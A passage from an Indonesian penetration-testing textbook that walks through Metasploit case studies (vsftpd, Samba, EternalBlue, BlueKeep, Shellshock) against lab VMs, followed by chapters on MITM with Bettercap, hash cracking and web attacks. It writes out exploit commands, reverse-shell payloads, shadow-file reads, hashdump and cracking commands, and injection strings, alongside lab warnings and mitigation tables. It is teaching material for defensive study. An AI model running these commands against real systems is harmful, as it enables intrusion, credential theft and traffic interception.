msf6 > use exploit/unix/ftp/vsftpd_234_backdoor msf6 > info  
Modul ini memiliki peringkat *excellent* dan tidak memerlukan payload terpisah karena  
backdoor memberikan shell perintah langsung.  
msf6 > show options msf6 > set RHOSTS 192.168.56.101  
**16.4 Eksekusi**  
msf6 > check \[+\] 192.168.56.101:21 - The target is vulnerable. msf6 > exploit \[*\] 192.168.56.101:21 - Banner: 220 (vsFTPd 2.3.4) \[*\] 192.168.56.101:21 - USER: 331 Please specify the password. \[+\] 192.168.56.101:21 - Backdoor service has been spawned, handling... \[+\] 192.168.56.101:21 - UID: uid=0(root) gid=0(root) \[*\] Found shell. \[*\] Command shell session 1 opened id uid=0(root) gid=0(root) hostname metasploitable  
Perhatikan bahwa shell yang diperoleh langsung memiliki hak **root** — dampak maksimum dari satu kerentanan.  
**16.5 Pasca-Eksploitasi**  
cat /etc/passwd cat /etc/shadow      # hash kata sandi, karena kita root uname -a  
Dengan akses root, penguji dapat membuktikan dampak penuh: membaca seluruh berkas sistem, termasuk hash kata sandi untuk latihan cracking (Bab 28).  
**16.6 Dampak Dunia Nyata**  
Backdoor pada paket perangkat lunak tepercaya menunjukkan bahaya *supply chain attack* : pengguna yang mengunduh dari sumber resmi pun bisa terinfeksi. Insiden  
serupa (mis. kompromi di jalur distribusi) berulang kali terjadi dalam sejarah,  
menegaskan pentingnya verifikasi tanda tangan kriptografis paket.  
**16.7 Deteksi dan Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Deteksi |  Pantau koneksi tak biasa ke port 6200; IDS dengan signature CVE-2011-2523 |  
| Mitigasi |  Perbarui vsftpd ke versi bersih; verifikasi hash/GPG paket sebelum instalasi |  
| Pencegahan jangka panjang |  Gunakan repositori tepercaya; batasi layanan FTP; pertimbangkan SFTP |  
  
   
**Latihan.** Setelah memperoleh shell, coba jalankan netstat -antp untuk melihat port  
6200 yang dibuka backdoor, lalu kembalikan VM ke snapshot bersih.  
**17. Studi Kasus: Samba usermap_script (CVE-2007-2447)**  
**17.1 Latar Belakang**  
Samba adalah implementasi protokol SMB/CIFS untuk Linux, memungkinkan berbagi  
berkas dengan sistem Windows. Versi 3.0.0 hingga 3.0.25rc3 memiliki kerentanan  
*command injection* pada opsi konfigurasi "username map script". Kfitur ini aktif, nama pengguna yang dikirim klien diteruskan ke sebuah skrip shell tanpa sanitasi,  
sehingga karakter khusus shell dapat menyisipkan perintah sewenang-wenang.  
Kerentanan ini dikenal sebagai CVE-2007-2447.  
**17.2 Identifikasi**  
msf6 > db_nmap -sV -p139,445 192.168.56.101 \[\*\] 445/tcp open netbios-ssn Samba smbd 3.0.20 msf6 > search usermap  
**17.3 Modul dan Konfigurasi**  
msf6 > use exploit/multi/samba/usermap_script msf6 > set RHOSTS 192.168.56.101 msf6 > set payload cmd/unix/reverse msf6 > set LHOST 192.168.56.1 msf6 > show options  
**17.4 Eksekusi**  
msf6 > exploit \[*\] Started reverse TCP handler on 192.168.56.1:4444 \[*\] Command shell session 1 opened id uid=0(root) gid=0(root) whoami root  
Sekali lagi, eksploitasi menghasilkan shell root. Kerentanan command injection pada  
layanan yang berjalan sebagai root memberikan dampak paling parah.  
**17.5 Mekanisme Teknis**  
Inti kerentanan adalah data pengguna yang tidak dipercaya mengalir ke pemanggilan  
shell. Nama pengguna seperti /=`nohup <perintah>` menyebabkan perintah di dalam  
backtick dieksekusi oleh shell. Ini adalah contoh klasik mengapa **input tidak**  
**tepercaya tidak boleh dimasukkan ke perintah shell .**  
**17.6 Deteksi dan Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Deteksi |  IDS signature CVE-2007-2447; pantau proses anak smbd yang mencurigakan |  
| Mitigasi |  Perbarui Samba; nonaktifkan "username map script" bila tak perlu |  
| Prinsip kode aman |  Validasi/escape input; hindari pemanggilan shell dari input eksternal |  
  
   
Pelajaran utama dari dua kasus pertama: layanan yang berjalan sebagai root dan menerima input tak tepercaya adalah kombinasi paling berbahaya. Prinsip *least*  
*privilege* (menjalankan layanan sebagai pengguna non-root) akan sangat  
mengurangi dampak.  
**18. Studi Kasus: UnrealIRCd Backdoor (CVE-2010-2075)**  
**18.1 Latar Belakang**  
UnrealIRCd adalah server IRC populer. Antara November 2009 dan Juni 2010, arsip unduhan resminya disusupi sehingga memuat backdoor. Versi yang terinfeksi akan mengeksekusi perintah sistem apa pun yang diawali urutan karakter tertentu ("AB") pada koneksi IRC. Kerentanan ini dikenal sebagai CVE-2010-2075 — contoh lain  
serangan rantai pasok.  
**18.2 Identifikasi**  
msf6 > db_nmap -sV -p6667 192.168.56.101 \[\*\] 6667/tcp open irc UnrealIRCd msf6 > search unreal  
**18.3 Eksekusi**  
msf6 > use exploit/unix/irc/unreal_ircd_3281_backdoor msf6 > set RHOSTS 192.168.56.101 msf6 > set payload cmd/unix/reverse msf6 > set LHOST 192.168.56.1 msf6 > exploit \[\*\] Command shell session 1 opened id uid=0(root) gid=0(root)  
**18.4 Dampak dan Mitigasi**  
Seperti vsftpd, kasus ini menegaskan pentingnya memverifikasi integritas perangkat  
lunak yang diunduh. Mitigasi: perbarui ke versi bersih, verifikasi checksum/tanda  
tangan, dan pantau proses anak yang tidak wajar dari layanan IRC.  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Deteksi |  IDS signature; anomali proses dari layanan IRC |  
| Mitigasi |  Patch; verifikasi GPG; least privilege |  
  
   
**19. Studi Kasus: distcc (CVE-2004-2687)**  
**19.1 Latar Belakang**  
distcc adalah alat untuk mendistribusikan kompilasi kode ke beberapa mesin. Jika  
dikonfigurasi tanpa pembatasan akses yang tepat, daemon distcc dapat menerima  
dan menjalankan perintah dari klien mana pun — pada dasarnya eksekusi kode jarak  
jauh berdasarkan desain yang salah dikonfigurasi. Dikenal sebagai CVE-2004-2687.  
**19.2 Eksekusi**  
msf6 > use exploit/unix/misc/distcc_exec msf6 > set RHOSTS 192.168.56.101 msf6 > set payload cmd/unix/reverse msf6 > set LHOST 192.168.56.1 msf6 > exploit id uid=1(daemon) gid=1(daemon)  
Perhatikan perbedaan penting: di sini shell berjalan sebagai pengguna daemon , bukan root. Ini mengilustrasikan nilai *least privilege* — dampak awal lebih terbatas, dan penyerang perlu langkah eskalasi tambahan (Bab 31) untuk mencapai root.  
**19.3 Mitigasi**  
Batasi akses distcc hanya ke host tepercaya melalui --allow , jalankan di jaringan  
terisolasi, dan nonaktifkan bila tidak digunakan. Kasus ini menunjukkan bahwa  
**kesalahan konfigurasi** sama berbahayanya dengan bug kode.  
**20. Studi Kasus: Java RMI Server**  
**20.1 Latar Belakang**  
Java RMI ( *Remote Method Invocation* ) memungkinkan objek Java dipanggil dari jarak jauh. Konfigurasi default tertentu mengizinkan pemuatan kelas dari jarak jauh, sehingga penyerang dapat memaksa server memuat dan menjalankan kode Java sewenang-wenang. Metasploit menyediakan modul untuk menyalahgunakan registry  
RMI yang terbuka.  
**20.2 Eksekusi**  
msf6 > use exploit/multi/misc/java_rmi_server msf6 > set RHOSTS 192.168.56.101 msf6 > set payload java/meterpreter/reverse_tcp msf6 > set LHOST 192.168.56.1 msf6 > exploit  
\[\*\] Meterpreter session 1 opened meterpreter > sysinfo  
**20.3 Catatan Payload Java**  
Kasus ini memperkenalkan payload berbasis Java ( java/meterpreter/reverse_tcp ), yang  
berjalan di JVM lintas-platform. Ini menunjukkan fleksibilitas Metasploit dalam  
menyesuaikan payload dengan teknologi target.  
**20.4 Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Mitigasi |  Nonaktifkan pemuatan kelas jarak jauh; perbarui JVM; batasi akses jaringan ke port RMI |  
| Deteksi |  Pantau lalu lintas RMI yang tidak biasa dan pemuatan kelas eksternal |  
  
   
**21. Studi Kasus: Apache Tomcat Manager**  
**21.1 Latar Belakang**  
Apache Tomcat adalah server aplikasi Java yang menjalankan aplikasi web berbasis servlet/JSP. Tomcat menyertakan aplikasi "Manager" yang memungkinkan  
administrator menyebarkan (deploy) aplikasi baru melalui antarmuka web. Jika Manager dapat diakses dan kredensialnya lemah atau default (mis. tomcat:tomcat , admin:admin ), penyerang dapat menyebarkan aplikasi WAR berbahaya yang memberikan eksekusi kode jarak jauh.  
**21.2 Identifikasi**  
msf6 > db_nmap -sV -p8080,8180 192.168.56.101 \[\*\] 8180/tcp open http Apache Tomcat/Coyote JSP engine msf6 > search tomcat  
**21.3 Langkah 1 — Brute-Force Kredensial Manager**  
msf6 > use auxiliary/scanner/http/tomcat_mgr_login msf6 > set RHOSTS 192.168.56.101 msf6 > set RPORT 8180 msf6 > run  
\[+\] 192.168.56.101:8180 - Login Successful: tomcat:tomcat  
**21.4 Langkah 2 — Deploy WAR Berbahaya**  
msf6 > use exploit/multi/http/tomcat_mgr_upload msf6 > set RHOSTS 192.168.56.101 msf6 > set RPORT 8180 msf6 > set HttpUsername tomcat msf6 > set HttpPassword tomcat msf6 > set payload java/meterpreter/reverse_tcp msf6 > set LHOST 192.168.56.1 msf6 > exploit \[\*\] Meterpreter session 1 opened  
**21.5 Pelajaran Dua-Langkah**  
Kasus ini mengajarkan pola serangan dua langkah yang sangat umum: **kredensial**  
**lemah → eksekusi kode** . Banyak pelanggaran dunia nyata dimulai bukan dari bug  
eksotis, melainkan dari kata sandi default yang tak pernah diganti.  
**21.6 Deteksi dan Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Deteksi |  Pantau upaya login Manager; log deploy WAR yang tak terjadwal |  
| Mitigasi |  Ganti semua kredensial default; batasi akses Manager per-IP; hapus Manager bila tak perlu; kata sandi |  
| kuat |    |  
  
   
**22. Studi Kasus: PHP CGI Argument Injection (CVE-2012-1823)**  
**22.1 Latar Belakang**  
KPHP dijalankan sebagai CGI, parameter query tertentu dapat diselewengkan  
menjadi argumen baris perintah bagi biner PHP. Dengan menyisipkan opsi seperti -d ,  
penyerang dapat mengubah konfigurasi PHP saat runtime dan mengeksekusi kode  
sewenang-wenang. Kerentanan ini dikenal sebagai CVE-2012-1823.  
**22.2 Identifikasi**  
msf6 > db_nmap -sV -p80 192.168.56.101 msf6 > search php_cgi  
**22.3 Eksekusi**  
msf6 > use exploit/multi/http/php_cgi_arg_injection msf6 > set RHOSTS 192.168.56.101 msf6 > set payload php/meterpreter/reverse_tcp msf6 > set LHOST 192.168.56.1 msf6 > exploit \[\*\] Meterpreter session 1 opened meterpreter > getuid Server username: www-data  
**22.4 Dampak dan Mitigasi**  
Akses awal sebagai www-data (pengguna web server) membuka jalan ke berkas  
aplikasi dan sering ke database. Mitigasi: perbarui PHP, hindari menjalankan PHP  
sebagai CGI (gunakan PHP-FPM), dan terapkan prinsip least privilege pada akun web  
server.  
**23. Studi Kasus: SMB — EternalBlue (MS17-010)**  
Studi kasus ini hanya boleh dipraktikkan terhadap VM Windows tak-ber-patch yang  
Anda buat sendiri di laboratorium terisolasi. EternalBlue berdampak sangat besar  
dan tidak boleh diarahkan ke sistem mana pun di luar lab Anda.  
**23.1 Latar Belakang**  
EternalBlue adalah eksploitasi terhadap kerentanan dalam implementasi protokol SMBv1 Microsoft, diidentifikasi sebagai MS17-010 (mencakup CVE-2017-0143 hingga  
0148). Kerentanan ini memungkinkan eksekusi kode jarak jauh tanpa autentikasi. Eksploitasi ini awalnya dikembangkan oleh badan intelijen, bocor ke publik oleh kelompok "Shadow Brokers" pada 2017, dan kemudian menjadi mesin penyebaran worm ransomware **WannaCry** dan **NotPetya** yang menyebabkan kerugian global miliaran dolar.  
**23.2 Identifikasi**  
**Deteksi via Nmap NSE nmap --script smb-vuln-ms17-010 -p445 10.0.0.20 # Atau via modul auxiliary Metasploit msf6 > use auxiliary/scanner/smb/smb_ms17_010 msf6 > set RHOSTS 10.0.0.20 msf6 > run \[+\] 10.0.0.20:445 - Host is likely VULNERABLE to MS17-010!**  
**23.3 Eksekusi**  
msf6 > use exploit/windows/smb/ms17_010_eternalblue msf6 > set RHOSTS 10.0.0.20 msf6 > set payload windows/x64/meterpreter/reverse_tcp msf6 > set LHOST 10.0.0.1 msf6 > check msf6 > exploit \[\*\] Meterpreter session 1 opened meterpreter > getuid Server username: NT AUTHORITY\SYSTEM  
Eksploitasi memberikan hak **SYSTEM** — tingkat tertinggi di Windows — tanpa memerlukan kredensial apa pun. Inilah mengapa kerentanan ini dinilai Critical dengan skor CVSS tertinggi.  
**23.4 Pasca-Eksploitasi Windows**  
meterpreter > sysinfo meterpreter > hashdump meterpreter > run post/windows/gather/enum_logged_on_users  
**23.5 Dampak Dunia Nyata: WannaCry**  
Pada Mei 2017, worm WannaCry memanfaatkan EternalBlue untuk menyebar secara otomatis antar-komputer, mengenkripsi berkas dan menuntut tebusan. Dalam hitungan hari, ratusan ribu komputer di lebih dari 150 negara terdampak, termasuk rumah sakit, pabrik, dan instansi pemerintah. Yang memilukan: Microsoft telah merilis  
tambalan MS17-010 **dua bulan sebelumnya** . Organisasi yang menerapkan patch  
tepat waktu tidak terdampak.  
**23.6 Deteksi dan Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Deteksi |  IDS signature MS17-010; pantau lalu lintas SMBv1 anomali; EDR |  
| Mitigasi utama |  Terapkan patch MS17-010;**nonaktifkan SMBv1**sepenuhnya |  
| Pertahanan jaringan |  Blokir port 445 di perimeter; segmentasi jaringan |  
| Pelajaran |  Manajemen patch yang disiplin adalah pertahanan terkuat |  
  
   
EternalBlue adalah studi kasus terbaik tentang mengapa *patch management*  
penting. Sebagian besar modul exploit Metasploit, termasuk ini, menyasar  
kerentanan yang **sudah ada tambalannya** . Disiplin memperbarui sistem akan  
menetralkan mayoritas serangan siap-pakai.  
**24. Studi Kasus: RDP — BlueKeep (CVE-2019-0708)**  
Seperti EternalBlue, hanya praktikkan terhadap VM Windows lama milik sendiri. Modul BlueKeep berisiko menyebabkan *crash* (BSOD) pada target, sehingga  
tergolong kurang stabil dan tidak boleh diarahkan ke sistem produksi atau milik  
pihak lain.  
**24.1 Latar Belakang**  
BlueKeep (CVE-2019-0708) adalah kerentanan eksekusi kode jarak jauh dalam  
layanan Remote Desktop (RDP) pada versi Windows lama (7, Server 2008, dan lebih  
tua). Kerentanan ini bersifat *wormable* — berpotensi menyebar otomatis seperti  
WannaCry — sehingga Microsoft mengeluarkan peringatan luar biasa, bahkan merilis  
tambalan untuk sistem yang sudah tidak didukung.  
**24.2 Identifikasi**  
msf6 > use auxiliary/scanner/rdp/cve_2019_0708_bluekeep msf6 > set RHOSTS 10.0.0.30 msf6 > run  
\[+\] 10.0.0.30:3389 - The target is vulnerable.  
**24.3 Eksekusi (Catatan Stabilitas)**  
msf6 > use exploit/windows/rdp/cve_2019_0708_bluekeep_rce msf6 > set RHOSTS 10.0.0.30 msf6 > set payload windows/x64/meterpreter/reverse_tcp msf6 > set LHOST 10.0.0.1 msf6 > set target       # pemilihan target memengaruhi stabilitas msf6 > check msf6 > exploit  
Modul ini memerlukan pengaturan target yang tepat sesuai konfigurasi memori VM; pilihan yang salah dapat membuat target *crash* alih-alih memberikan sesi. Ini mengilustrasikan bahwa tidak semua exploit "tekan tombol dan berhasil" — sebagian  
menuntut pemahaman dan kehati-hatian.  
**24.4 Deteksi dan Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Mitigasi |  Patch CVE-2019-0708; aktifkan Network Level Authentication (NLA); nonaktifkan RDP bila |  
| tak perlu |    |  
| Pertahanan |  Jangan ekspos RDP ke internet; gunakan VPN/gateway; batasi per-IP |  
| jaringan |    |  
| Deteksi |  Pantau koneksi RDP anomali dan upaya pra-autentikasi |  
  
   
**25. Studi Kasus: Shellshock (CVE-2014-6271)**  
**25.1 Latar Belakang**  
Shellshock adalah keluarga kerentanan dalam shell Bash yang diungkap pada 2014.  
Bash salah menangani variabel lingkungan yang berisi definisi fungsi, sehingga kode  
setelah definisi fungsi dapat dieksekusi. Dampaknya meluas karena banyak layanan  
- terutama skrip CGI pada web server — meneruskan input pengguna ke variabel  
lingkungan Bash. Kerentanan utama dikenal sebagai CVE-2014-6271.  
**25.2 Mekanisme**  
Payload klasik Shellshock menyisipkan string seperti () { :;};  ke header  
HTTP (mis. User-Agent). Kskrip CGI meneruskan header ini ke Bash sebagai  
variabel lingkungan, perintah setelah definisi fungsi kosong dieksekusi di server.  
**25.3 Identifikasi dan Eksekusi**  
**Deteksi via Nmap NSE nmap -sV --script http-shellshock -p80 192.168.56.101 # Eksploitasi via Metasploit msf6 > use exploit/multi/http/apache_mod_cgi_bash_env_exec msf6 > set RHOSTS 192.168.56.101 msf6 > set TARGETURI /cgi-bin/ msf6 > set payload linux/x86/meterpreter/reverse_tcp msf6 > set LHOST 192.168.56.1 msf6 > exploit**  
**25.4 Dampak Dunia Nyata**  
Karena Bash ada di mana-mana (server Linux, perangkat jaringan, bahkan beberapa perangkat IoT), Shellshock dianggap salah satu kerentanan paling berdampak dalam  
sejarah. Penyerang dengan cepat memindai internet untuk server CGI yang rentan  
dalam hitungan jam setelah pengungkapan.  
**25.5 Deteksi dan Mitigasi**  
  
|  |  |  
| - | - |  
| **Aspek** |  **Tindakan** |  
| Deteksi |  WAF/IDS mendeteksi pola  () { :;};di header; log CGI anomali |  
| Mitigasi |  Perbarui Bash segera; hindari CGI berbasis Bash; gunakan WAF |  
| Prinsip |  Input tak tepercaya tidak boleh mencapai interpreter secara mentah |  
  
   
**25.6 Rangkuman Bagian III**  
Sepuluh studi kasus di bagian ini mencakup berbagai vektor: backdoor rantai pasok (vsftpd, UnrealIRCd), command injection (Samba, Shellshock), kesalahan konfigurasi (distcc, Tomcat), kerentanan protokol (EternalBlue, BlueKeep), dan kelemahan runtime (PHP CGI, Java RMI). Meski berbeda-beda, semuanya mengikuti pola metodologis yang sama dan semuanya memiliki mitigasi yang jelas — hampir selalu berpusat pada **patch, konfigurasi aman, least privilege, dan validasi input** .  
B A G I A N I V  
**Kombinasi Alat dan Teknik Lanjutan**  
Metasploit jarang bekerja sendirian. Bagian ini membahas cara memadukannya  
dengan Nmap, Bettercap, pemecah kata sandi, serta teknik lanjutan untuk  
aplikasi web, Active Directory, eskalasi hak, dan pergerakan lateral.  
**26. Kombinasi Metasploit dengan Alat Lain**  
Seorang penguji yang matang memahami bahwa setiap alat memiliki kekuatannya  
sendiri. Metasploit adalah mesin eksploitasi dan orkestrasi, tetapi ia bersinar k 
dipadukan dengan alat spesialis.  
**26.1 Peta Rantai Alat**  
  
|  |  |  |  
| - | - | - |  
| **Alat** |  **Peran** |  **Titik integrasi** |  
| Nmap |  Pemetaan port & layanan |  db_nmap/  db_import |  
| Nessus/OpenVAS |  Pemindaian kerentanan mendalam |  Impor →  vulns |  
| Searchsploit |  Pencarian exploit publik (Exploit-DB) |  Menuntun pemilihan modul |  
| Bettercap |  Analisis & MITM jaringan lokal |  Capture kredensial → modul  \*\_login |  
| Wireshark/tcpdump |  Analisis paket |  Verifikasi trafik eksploitasi |  
| John/Hashcat |  Pemecahan hash kata sandi |  Memproses hasil  hashdump |  
| Responder |  Peracunan LLMNR/NBT-NS (lab AD) |  Tangkap hash → crack →  psexec |  
| CrackMapExec |  Validasi kredensial massal (lab AD) |  Konfirmasi akses sebelum psexec |  
| BloodHound |  Pemetaan relasi Active Directory |  Perencanaan jalur serangan AD |  
| Hydra |  Brute-force protokol beragam |  Alternatif modul brute Metasploit |  
  
   
**26.2 Kombo A: Nmap → Searchsploit → Metasploit**  
1. **Nmap** : nmap -sV -oX s.xml 192.168.56.101 → temukan "vsftpd 2.3.4".  
2. **Searchsploit** : searchsploit vsftpd 2.3.4 → konfirmasi exploit tersedia.  
3. **Metasploit** : search vsftpd → use → exploit .  
**26.3 Kombo B: hashdump → John the Ripper**  
meterpreter > hashdump # salin hash ke berkas  
john --format=nt hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt john --show hashes.txt  
**26.4 Kombo C: Nmap NSE → Metasploit untuk SMB**  
nmap --script smb-vuln-ms17-010 -p445 10.0.0.0/24 -oX smb.xml # host rentan terdeteksi, lalu  
msf6 > use exploit/windows/smb/ms17_010_eternalblue  
**26.5 Kombo D: Alur Active Directory**  
Pola khas pada lab Windows Server: **Responder** menangkap hash NTLMv2 saat perangkat mencari sumber daya jaringan → **Hashcat** memecahkan hash → kredensial dipakai pada modul exploit/windows/smb/psexec Metasploit untuk bergerak lateral. Rangkaian ini mengajarkan mengapa menonaktifkan protokol lama (LLMNR/NBT-NS) dan segmentasi jaringan sangat penting.  
Prinsip utama: pikirkan dalam bentuk *rantai* , bukan alat tunggal. Setiap alat menghasilkan keluaran yang menjadi masukan alat berikutnya. Penguji yang mahir adalah yang memahami aliran data antar-alat ini.  
**27. Bettercap dan Serangan Man-in-the-Middle**  
Teknik MITM menyadap komunikasi. Di Indonesia, penyadapan tanpa hak dilarang  
keras oleh UU ITE Pasal 31. Seluruh langkah bab ini hanya untuk jaringan  
laboratorium milik sendiri yang terisolasi total.  
**27.1 Apa itu Bettercap**  
Bettercap adalah kerangka kerja serbaguna untuk pengintaian dan serangan  
jaringan: pemindaian host, ARP spoofing, sniffing, manipulasi lalu lintas, serangan terhadap Wi-Fi dan Bluetooth Low Energy. Dalam konteks pembelajaran, ia memperlihatkan betapa rapuhnya jaringan lokal tanpa enkripsi dan proteksi layer-2.  
**27.2 Konsep ARP Spoofing**  
Pada jaringan lokal, perangkat menemukan satu sama lain melalui tabel ARP yang memetakan IP ke MAC. ARP tidak memiliki autentikasi, sehingga penyerang di segmen yang sama dapat mengirim balasan ARP palsu yang mengklaim bahwa MAC  
penyerang adalah milik gateway. Akibatnya, lalu lintas korban mengalir melalui  
mesin penyerang — posisi *man-in-the-middle* .  
**27.3 Penggunaan Dasar (Lab)**  
**Menjalankan Bettercap pada antarmuka laboratorium sudo bettercap -iface eth0 # Di dalam shell Bettercap, terhadap host lab Anda sendiri: net.probe on                              # temukan host di subnet set arp.spoof.targets 192.168.56.101      # tetapkan target lab arp.spoof on                              # mulai posisi MITM net.sniff on                              # amati lalu lintas yang lewat**  
**27.4 Modul Bettercap**  
  
|  |  |  
| - | - |  
| **Modul** |  **Fungsi** |  
| net.probe |  Menemukan host di jaringan |  
| net.recon |  Memantau host yang aktif |  
| arp.spoof |  ARP spoofing untuk MITM |  
| net.sniff |  Menangkap & menampilkan lalu lintas |  
| http.proxy |  Proxy HTTP untuk manipulasi |  
| dns.spoof |  Memalsukan jawaban DNS |  
  
   
**27.5 Mengapa Dikombinasikan dengan Metasploit**  
Dalam skenario lab, posisi MITM dapat mengungkap kredensial yang dikirim lewat protokol tak-terenkripsi (FTP, HTTP, Telnet). Kredensial ini kemudian dapat diuji pada  
modul \*\_login Metasploit untuk membuktikan dampak. Rangkaian ini memperlihatkan  
bahaya nyata dari protokol plaintext.  
**27.6 Pelajaran Bertahan dari Bettercap**  
  
|  |  |  
| - | - |  
| **Ancaman yang didemonstrasikan** |  **Mitigasi** |  
| ARP spoofing |  Dynamic ARP Inspection (DAI), port security pada switch |  
| Sniffing kredensial |  Enkripsi menyeluruh (TLS/SSH); matikan protokol plaintext |  
| DNS spoofing |  DNSSEC; DNS terenkripsi (DoH/DoT) |  
| Rogue gateway |  802.1X; segmentasi VLAN; pemantauan ARP |  
  
   
Nilai edukatif Bettercap bukanlah "cara menyadap orang", melainkan **membuktikan**  
**mengapa enkripsi menyeluruh dan proteksi layer-2 itu wajib** . Setelah menyaksikan betapa mudahnya lalu lintas plaintext disadap di lab, seorang administrator tidak akan pernah lagi membiarkan Telnet atau FTP polos berjalan.  
**28. Pemecahan Kata Sandi: John the Ripper dan Hashcat**  
**28.1 Mengapa Kata Sandi Di-hash**  
Sistem yang aman tidak menyimpan kata sandi dalam teks biasa, melainkan sebagai  
*hash* satu arah. Kpenguji memperoleh hash (mis. dari /etc/shadow atau hashdump ),  
ia dapat mencoba memulihkan kata sandi asli untuk membuktikan kelemahan  
kebijakan kata sandi.  
**28.2 Jenis Serangan**  
**Dictionary Attack**  
Mencoba kata-kata dari daftar (wordlist) seperti rockyou.txt. Cepat dan efektif  
terhadap kata sandi umum.  
**Brute-Force Attack**  
Mencoba semua kombinasi karakter. Lambat tetapi pasti untuk kata sandi pendek.  
**Rule-Based Attack**  
Memodifikasi kata dalam wordlist dengan aturan (mis. menambah angka,  
mengganti huruf), menangkap variasi umum.  
**Mask Attack**  
Brute-force terarah berdasarkan pola yang diketahui (mis. 8 karakter diawali huruf  
kapital).  
**28.3 John the Ripper**  
**Memecahkan hash NT Windows john --format=nt hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt**  
**Memecahkan /etc/shadow Linux unshadow /etc/passwd /etc/shadow > crack.txt john crack.txt # Melihat hasil john --show hashes.txt**  
**28.4 Hashcat**  
Hashcat memanfaatkan GPU untuk kecepatan jauh lebih tinggi. Setiap jenis hash  
memiliki kode mode.  
**Dictionary attack pada hash NTLM (mode 1000) hashcat -m 1000 hashes.txt rockyou.txt**  
**Dengan aturan**  
hashcat -m 1000 hashes.txt rockyou.txt -r rules/best64.rule  
**Mask attack: 8 karakter, semua lowercase**  
hashcat -m 1000 hashes.txt -a 3 ?l?l?l?l?l?l?l?l  
  
|  |  |  
| - | - |  
| **Mode Hashcat** |  **Jenis Hash** |  
| 0 |  MD5 |  
| 100 |  SHA1 |  
| 1000 |  NTLM |  
| 1800 |  sha512crypt (Linux) |  
| 5600 |  NetNTLMv2 |  
| 22000 |  WPA-PBKDF2 |  
  
   
**28.5 Integrasi dengan Metasploit**  
Alur umum: hashdump di Meterpreter → simpan hash → pecahkan dengan John/Hashcat  
→ gunakan kredensial yang dipulihkan untuk mengakses sistem lain (pass-the-  
password). Metasploit juga memiliki modul auxiliary/analyze/crack_windows yang  
membungkus John.  
**28.6 Pelajaran Bertahan**  
  
|  |  |  
| - | - |  
| **Kelemahan** |  **Mitigasi** |  
| Kata sandi lemah |  Kebijakan kata sandi kuat; passphrase panjang |  
| Hash cepat (MD5/NTLM) |  Gunakan algoritma lambat (bcrypt, Argon2) |  
| Tanpa salt |  Selalu gunakan salt unik per-pengguna |  
| Penggunaan ulang kata sandi |  Manajer kata sandi; MFA |  
  
   
**29. Eksploitasi Aplikasi Web dan OWASP Top 10**  
Aplikasi web adalah permukaan serang terbesar di internet modern. Latihan  
dilakukan terhadap DVWA dan OWASP Juice Shop di laboratorium.  
**29.1 OWASP Top 10**  
OWASP menerbitkan daftar sepuluh risiko keamanan aplikasi web paling kritis, yang  
menjadi rujukan standar industri:  
  
|  |  |  |  
| - | - | - |  
| **Peringkat** |  **Kategori** |  **Inti** |  
| A01 |  Broken Access Control |  Kontrol akses yang dapat dilewati |  
| A02 |  Cryptographic Failures |  Perlindungan data yang lemah |  
| A03 |  Injection |  SQLi, command injection, dll |  
| A04 |  Insecure Design |  Kelemahan pada desain |  
| A05 |  Security Misconfiguration |  Konfigurasi tidak aman |  
| A06 |  Vulnerable Components |  Komponen usang/rentan |  
| A07 |  Auth Failures |  Autentikasi yang lemah |  
| A08 |  Data Integrity Failures |  Deserialisasi tak aman, dll |  
| A09 |  Logging Failures |  Pemantauan yang kurang |  
| A10 |  SSRF |  Server-Side Request Forgery |  
  
   
**29.2 Enumerasi Web dengan Metasploit**  
msf6 > use auxiliary/scanner/http/dir_scanner msf6 > set RHOSTS 192.168.56.101 msf6 > run  
msf6 > use auxiliary/scanner/http/http_header msf6 > set RHOSTS 192.168.56.101 msf6 > run  
**29.3 SQL Injection (Konseptual)**  
SQL Injection terjadi kinput pengguna masuk ke query database tanpa sanitasi. Contoh klasik: input ' OR '1'='1 pada form login dapat melewati autentikasi. Dampaknya berkisar dari pelewatan login hingga pembacaan seluruh database. Alat  
spesialis seperti **sqlmap** mengotomatiskan deteksi dan eksploitasi.  
**sqlmap terhadap target lab sqlmap -u "http://192.168.56.101/vuln.php?id=1" --dbs**  
**Mitigasi:** gunakan *prepared statements* /parameterized query, validasi input, dan prinsip least privilege pada akun database.  
**29.4 Cross-Site Scripting (XSS)**  
XSS menyisipkan skrip jahat yang dieksekusi di browser korban. Jenisnya: *Reflected*  
(dari permintaan), *Stored* (tersimpan di server), dan *DOM-based* . Dampak: pencurian  
sesi, defacement, phishing. **Mitigasi:** output encoding, Content Security Policy (CSP),  
dan validasi input.  
**29.5 Command Injection & File Upload**  
*Command injection* memungkinkan input mencapai shell sistem (lihat kembali  
Shellshock, Samba). *Unrestricted file upload* memungkinkan penyerang mengunggah  
*web shell* . Metasploit dapat menghasilkan payload PHP/JSP/ASP untuk latihan  
pengujian unggah berkas di lab.  
**29.6 Alat Web Pelengkap**  
  
|  |  |  
| - | - |  
| **Alat** |  **Fungsi** |  
| Burp Suite |  Proxy pengujian web, intersepsi & manipulasi |  
| OWASP ZAP |  Proxy pengujian web sumber terbuka |  
| sqlmap |  Otomasi SQL injection |  
| Nikto |  Pemindai kerentanan web |  
| Gobuster/ffuf |  Penemuan direktori & berkas |  
| WPScan |  Pemindai khusus WordPress |  
  
   
Untuk pendalaman kerentanan web, DVWA dan OWASP Juice Shop lebih tepat  
daripada Metasploit, karena keduanya dirancang sebagai sasaran latihan web  
dengan tingkat kesulitan bertahap. Metasploit melengkapi dengan modul eksploitasi dan payload web.  
**30. Serangan Active Directory di Laboratorium**  
Bab ini mengasumsikan laboratorium Active Directory milik sendiri (Windows  
Server + beberapa klien Windows) yang terisolasi. Jangan terapkan pada domain  
organisasi mana pun tanpa izin tertulis.  
**30.1 Apa itu Active Directory**  
Active Directory (AD) adalah layanan direktori Microsoft yang mengelola pengguna, komputer, dan kebijakan dalam jaringan organisasi. Karena AD mengontrol autentikasi dan otorisasi di hampir semua lingkungan korporat, ia menjadi target  
